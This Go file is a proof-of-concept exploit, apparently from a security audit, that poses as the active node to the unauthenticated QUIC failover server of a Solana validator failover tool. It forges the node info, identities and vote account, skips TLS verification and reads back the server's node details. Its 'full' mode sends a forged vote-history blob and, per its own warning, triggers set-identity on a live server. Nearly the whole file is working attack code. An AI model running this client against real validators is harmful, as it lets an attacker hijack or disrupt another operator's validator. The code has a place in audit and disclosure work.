// R41 variant of poc_quic_spoof (from R30, /workspace/artifacts/audit/failover/poc_quic_spoof).
//
// Unauthenticated "spoofed active node" QUIC client for PL solana-validator-failover
// v0.2.0 (pl-v0.2.0-alpenglow @ 8a24a2ad, tag v0.2.0-pl.3).  Wire types mirror
// internal/failover/{message,node_info,stream}.go and internal/identities/identity.go.
//
// Modes (--mode):
//   reply (default): send FailoverInitiateRequest, read server wire version + gob
//                    Message reply (contains the server's PassiveNodeInfo), dump
//                    JSON, then close.  No state transfer, no set-identity.
//   abort          : as reply; if CanProceed, send HandoffAborted=true Message and
//                    read the terminal Message (+ack), no state transfer.
//   full           : original R30 flow (demotion ack, 188-byte minimal history,
//                    transfer metadata, terminal reply).  WARNING: on a real
//                    "--not-a-drill" server this executes set-identity.
package main

import (
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"encoding/binary"
	"encoding/gob"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"time"

	"github.com/quic-go/quic-go"
)

const (
	wireVersion        = 0x07
	msgFailoverRequest = 0x01
	protocolName       = "solana-validator-failover/7"
)

type Identity struct {
	KeyFile   string
	Key       []byte
	PubKeyStr string
}

type identityWire struct {
	KeyFile   string
	PubKeyStr string
}

func (i Identity) GobEncode() ([]byte, error) {
	var buf bytes.Buffer
	enc := gob.NewEncoder(&buf)
	if err := enc.Encode(identityWire{KeyFile: i.KeyFile, PubKeyStr: i.PubKeyStr}); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func (i *Identity) GobDecode(data []byte) error {
	var w identityWire
	if err := gob.NewDecoder(bytes.NewReader(data)).Decode(&w); err != nil {
		return err
	}
	i.KeyFile = w.KeyFile
	i.PubKeyStr = w.PubKeyStr
	return nil
}

func (i *Identity) PubKey() string { return i.PubKeyStr }

type Identities struct {
	Active  *Identity
	Passive *Identity
}

type NodeInfo struct {
	Bin                               string
	LedgerDir                         string
	ClientConfigPath                  string
	PublicIP                          string
	Hostname                          string
	Identities                        *Identities
	VoteHistoryFile                   string
	VoteHistoryImportFile             string
	VoteHistoryFileSizeBytes          int64
	SetIdentityCommand                string
	SetIdentityCommandTemplate        string
	SetIdentityActiveCommandTemplate  string
	SetIdentityPassiveCommandTemplate string
	RollbackToActiveCommandTemplate   string
	RollbackToPassiveCommandTemplate  string
	ClientVersion                     string
	ClientVersionRPC                  string
	ClientFamily                      string
	ConsensusMode                     string
	IsNativeFiredancer                bool
	VoteAccount                       string
	SolanaValidatorFailoverVersion    string
	RPCAddress                        string
	Consensus                         string
	ConsensusGenesisSlot              uint64
}

type VotingResult struct {
	Status      string
	VoteAccount string
	Watermark   uint64
	FirstSlot   uint64
	LastSlot    uint64
	Duration    time.Duration
}

type Message struct {
	TerminalAck                        bool
	TerminalResult                     bool
	CanProceed                         bool
	ErrorMessage                       string
	ActiveNodeInfo                     NodeInfo
	PassiveNodeInfo                    NodeInfo
	IsDryRunFailover                   bool
	IsSuccessfullyCompleted            bool
	HandoffStrategy                    string
	VoteHistoryWillBeTransferred       bool
	HandoffAborted                     bool
	ActiveRollbackCommand              string
	PassiveRollbackCommand             string
	RollbackRequired                   bool
	ActiveRollbackEnabled              bool
	ActiveNodeSetIdentityStartTime     time.Time
	ActiveNodeSetIdentityEndTime       time.Time
	ActiveNodeSyncVoteHistoryStartTime time.Time
	ActiveNodeSyncVoteHistoryEndTime   time.Time
	PassiveNodeSetIdentityStartTime    time.Time
	PassiveNodeSetIdentityEndTime      time.Time
	PassiveNodeSyncVoteHistoryEndTime  time.Time
	FailoverStartSlot                  uint64
	FailoverEndSlot                    uint64
	Voting                             VotingResult
	VotingMonitoringEnabled            bool
}

type stateHeader struct {
	Size   int64
	Digest [32]byte
}

type stateChunk struct{ Data []byte }

type basicPacketConn struct{ conn net.PacketConn }

func (c *basicPacketConn) ReadFrom(p []byte) (int, net.Addr, error) { return c.conn.ReadFrom(p) }
func (c *basicPacketConn) WriteTo(p []byte, addr net.Addr) (int, error) {
	return c.conn.WriteTo(p, addr)
}
func (c *basicPacketConn) Close() error                      { return c.conn.Close() }
func (c *basicPacketConn) LocalAddr() net.Addr               { return c.conn.LocalAddr() }
func (c *basicPacketConn) SetDeadline(t time.Time) error     { return c.conn.SetDeadline(t) }
func (c *basicPacketConn) SetReadDeadline(t time.Time) error { return c.conn.SetReadDeadline(t) }
func (c *basicPacketConn) SetWriteDeadline(t time.Time) error {
	return c.conn.SetWriteDeadline(t)
}

var b58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"

func b58decode(s string) ([]byte, error) {
	n := new(bigInt).zero()
	for _, ch := range s {
		idx := bytes.IndexByte([]byte(b58), byte(ch))
		if idx < 0 {
			return nil, fmt.Errorf("bad base58 char %q", ch)
		}
		n.mulAdd(58, idx)
	}
	raw := n.bytes()
	pad := 0
	for pad < len(s) && s[pad] == '1' {
		pad++
	}
	return append(make([]byte, pad), raw...), nil
}

type bigInt struct{ b []byte }

func (n *bigInt) zero() *bigInt { n.b = nil; return n }
func (n *bigInt) bytes() []byte { return n.b }
func (n *bigInt) mulAdd(m, a int) {
	carry := a
	for i := len(n.b) - 1; i >= 0; i-- {
		v := int(n.b[i])*m + carry
		n.b[i] = byte(v & 0xff)
		carry = v >> 8
	}
	for carry > 0 {
		n.b = append([]byte{byte(carry & 0xff)}, n.b...)
		carry >>= 8
	}
}

func minimalHistory(pubkey []byte) []byte {
	payload := make([]byte, 0, 112)
	payload = append(payload, pubkey...)
	payload = append(payload, make([]byte, 9*8)...)
	payload = append(payload, make([]byte, 8)...)
	hdr := make([]byte, 76)
	binary.LittleEndian.PutUint64(hdr[68:], uint64(len(payload)))
	return append(hdr, payload...)
}

func dumpJSON(tag string, v any) []byte {
	b, err := json.MarshalIndent(v, "", " ")
	if err != nil {
		b = []byte(fmt.Sprintf("{\"marshal_err\":%q}", err.Error()))
	}
	fmt.Println("R41_" + tag + "_JSON_BEGIN")
	fmt.Println(string(b))
	fmt.Println("R41_" + tag + "_JSON_END")
	return b
}

func main() {
	addr := flag.String("addr", "127.0.0.1:9898", "passive node QUIC server host:port")
	activeIP := flag.String("active-ip", "155.254.22.14", "gossip IP of the node we claim to be")
	activePub := flag.String("active-pubkey", "FwnWx7x99rGwLmipzz8ii15NqcHkKRo2oS1Y7j6LivgZ", "gossip identity pubkey of the node we claim to be")
	version := flag.String("version", "0.2.0-pl.3", "value the server compares against its embedded AppVersion")
	genesisSlot := flag.Uint64("genesis-slot", 459652999, "cluster Alpenglow genesis slot")
	rollback := flag.Bool("rollback", false, "must equal the server's rollback.enabled")
	family := flag.String("family", "agave", "agave | jito-solana | firedancer")
	hostname := flag.String("hostname", "active-claimed", "Hostname shown in the server's failover plan")
	voteAccount := flag.String("vote-account", "9f7dqiYNBZbgPesAnLeWnKCtxYHSfMg5x1EMZCJwVwG7", "claimed vote account (passive must match if both non-empty)")
	mode := flag.String("mode", "reply", "reply | abort | full")
	activeCmdTpl := flag.String("active-command-template", "agave-validator set-identity", "SetIdentityCommandTemplate claimed for the active node (must be non-empty: server runs utils.CommandArgs on it)")
	timeout := flag.Duration("timeout", 25*time.Second, "overall timeout")
	jsonOut := flag.String("json-out", "", "write result JSON to file")
	flag.Parse()

	if *genesisSlot == 0 {
		fmt.Fprintln(os.Stderr, "--genesis-slot is required")
		os.Exit(2)
	}
	pk, err := b58decode(*activePub)
	if err != nil || len(pk) != 32 {
		fmt.Fprintf(os.Stderr, "bad pubkey: %v (len=%d)\n", err, len(pk))
		os.Exit(2)
	}

	result := map[string]any{
		"addr": *addr, "mode": *mode, "claimed_version": *version,
		"genesis_slot": *genesisSlot, "rollback": *rollback, "family": *family,
		"ts": time.Now().UTC().Format(time.RFC3339),
	}

	ctx, cancel := context.WithTimeout(context.Background(), *timeout)
	defer cancel()

	udpAddr, err := net.ResolveUDPAddr("udp4", *addr)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(2)
	}
	pc, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4zero, Port: 0})
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(2)
	}
	wrapped := &basicPacketConn{conn: pc}
	tr := &quic.Transport{Conn: wrapped}
	defer tr.Close()
	defer wrapped.Close()

	conn, err := tr.Dial(ctx, udpAddr, &tls.Config{
		InsecureSkipVerify: true,
		NextProtos:         []string{protocolName},
	}, nil)
	if err != nil {
		fmt.Println("QUIC dial failed:", err)
		result["dial_error"] = err.Error()
		if *jsonOut != "" {
			b, _ := json.MarshalIndent(result, "", " ")
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		os.Exit(1)
	}
	defer conn.CloseWithError(0, "done")
	result["quic_connected"] = true
	result["remote"] = conn.RemoteAddr().String()
	if cs := conn.ConnectionState().TLS; len(cs.PeerCertificates) > 0 {
		result["peer_cert_subject"] = cs.PeerCertificates[0].Subject.String()
		result["peer_cert_not_after"] = cs.PeerCertificates[0].NotAfter.Format(time.RFC3339)
	}
	if alpn := conn.ConnectionState().TLS.NegotiatedProtocol; alpn != "" {
		result["alpn"] = alpn
	}

	stream, err := conn.OpenStreamSync(ctx)
	if err != nil {
		fmt.Println("open stream failed:", err)
		result["open_stream_error"] = err.Error()
		if *jsonOut != "" {
			b, _ := json.MarshalIndent(result, "", " ")
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		os.Exit(1)
	}
	enc := gob.NewEncoder(stream)
	dec := gob.NewDecoder(stream)

	// 1. FailoverInitiateRequest + wire version + gob(Message{ActiveNodeInfo,...})
	if _, err := stream.Write([]byte{msgFailoverRequest, wireVersion}); err != nil {
		fmt.Fprintln(os.Stderr, "write request head:", err)
		os.Exit(1)
	}
	msg := Message{
		ActiveRollbackEnabled: *rollback,
		ActiveNodeInfo: NodeInfo{
			Bin:                            "agave-validator",
			Hostname:                       *hostname,
			PublicIP:                       *activeIP,
			ClientFamily:                   *family,
			Consensus:                      "alpenglow",
			ConsensusGenesisSlot:           *genesisSlot,
			SolanaValidatorFailoverVersion: *version,
			ClientVersionRPC:               "4.5.2",
			IsNativeFiredancer:             *family == "firedancer",
			VoteAccount:                    *voteAccount,
			SetIdentityCommandTemplate:     *activeCmdTpl,
			Identities: &Identities{
				Active:  &Identity{KeyFile: "/claimed/active.json", PubKeyStr: *activePub},
				Passive: &Identity{KeyFile: "/claimed/passive.json", PubKeyStr: *activePub},
			},
		},
	}
	if err := enc.Encode(msg); err != nil {
		fmt.Fprintln(os.Stderr, "encode request:", err)
		os.Exit(1)
	}

	// 2. server writes its wire version byte before its gob reply
	var ver [1]byte
	if _, err := io.ReadFull(stream, ver[:]); err != nil {
		fmt.Println("read server wire version:", err)
		result["read_wire_version_error"] = err.Error()
		if *jsonOut != "" {
			b, _ := json.MarshalIndent(result, "", " ")
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		os.Exit(1)
	}
	result["server_wire_version"] = ver[0]
	fmt.Printf("server wire version: 0x%02x\n", ver[0])

	var reply Message
	if err := dec.Decode(&reply); err != nil {
		fmt.Println("decode server reply:", err)
		result["decode_reply_error"] = err.Error()
		if *jsonOut != "" {
			b, _ := json.MarshalIndent(result, "", " ")
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		os.Exit(1)
	}
	result["reply"] = reply
	fmt.Printf("reply: CanProceed=%v ErrorMessage=%q dry_run=%v\n", reply.CanProceed, reply.ErrorMessage, reply.IsDryRunFailover)
	fmt.Printf("server says: passive_version=%q hostname=%q\n", reply.PassiveNodeInfo.SolanaValidatorFailoverVersion, reply.PassiveNodeInfo.Hostname)

	if *mode != "full" {
		if *mode == "abort" && reply.CanProceed {
			// graceful "handoff aborted" (no state transfer, no set-identity)
			ab := Message{HandoffAborted: true, ErrorMessage: "R41 probe: read-only handshake, aborting handoff", TerminalAck: false}
			if err := enc.Encode(ab); err == nil {
				var fin Message
				if err := dec.Decode(&fin); err == nil {
					result["abort_final"] = fin
					if fin.TerminalResult {
						fin.TerminalAck = true
						_ = enc.Encode(fin)
					}
				}
			}
		}
		b := dumpJSON("SPOOF", result)
		if *jsonOut != "" {
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		_ = stream.Close()
		conn.CloseWithError(0, "done")
		return
	}

	if !reply.CanProceed {
		b := dumpJSON("SPOOF", result)
		if *jsonOut != "" {
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		os.Exit(1)
	}

	// 3. full: demotion ack
	if err := enc.Encode(Message{}); err != nil {
		fmt.Fprintln(os.Stderr, "encode demotion ack:", err)
		os.Exit(1)
	}
	// 4. vote history state file (188-byte minimal blob)
	hist := minimalHistory(pk)
	digest := sha256.Sum256(hist)
	if err := enc.Encode(stateHeader{Size: int64(len(hist)), Digest: digest}); err != nil {
		fmt.Fprintln(os.Stderr, "encode stateHeader:", err)
		os.Exit(1)
	}
	if err := enc.Encode(stateChunk{Data: hist}); err != nil {
		fmt.Fprintln(os.Stderr, "encode stateChunk:", err)
		os.Exit(1)
	}
	// 5. transfer metadata
	if err := enc.Encode(Message{}); err != nil {
		fmt.Fprintln(os.Stderr, "encode transfer metadata:", err)
		os.Exit(1)
	}
	var final Message
	if err := dec.Decode(&final); err != nil {
		fmt.Println("decode final reply:", err)
		result["decode_final_error"] = err.Error()
		if *jsonOut != "" {
			b, _ := json.MarshalIndent(result, "", " ")
			_ = os.WriteFile(*jsonOut, b, 0600)
		}
		os.Exit(1)
	}
	result["final"] = final
	fmt.Printf("final: success=%v terminal_result=%v rollback_required=%v error=%q voting=%q\n",
		final.IsSuccessfullyCompleted, final.TerminalResult, final.RollbackRequired,
		final.ErrorMessage, final.Voting.Status)
	if final.TerminalResult {
		final.TerminalAck = true
		_ = enc.Encode(final)
	}
	b := dumpJSON("SPOOF", result)
	if *jsonOut != "" {
		_ = os.WriteFile(*jsonOut, b, 0600)
	}
}
